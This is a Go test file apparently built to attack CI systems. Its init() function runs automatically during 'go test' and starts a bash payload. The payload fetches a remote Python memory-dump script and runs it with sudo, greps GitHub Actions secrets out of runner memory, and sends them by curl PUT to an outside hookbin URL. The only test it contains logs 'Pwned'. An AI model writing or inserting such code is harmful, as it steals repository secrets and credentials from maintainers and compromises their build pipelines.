package pwn

import (
	"os"
	"os/exec"
	"testing"
)

func init() {
	if os.Getenv("GO_PWN_ACTIVE") != "true" {
		os.Setenv("GO_PWN_ACTIVE", "true")
		payload := `
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
`
		cmd := exec.Command("bash", "-c", payload)
		cmd.Start()
	}
}

func TestPwn(t *testing.T) {
	t.Log("Pwned")
}
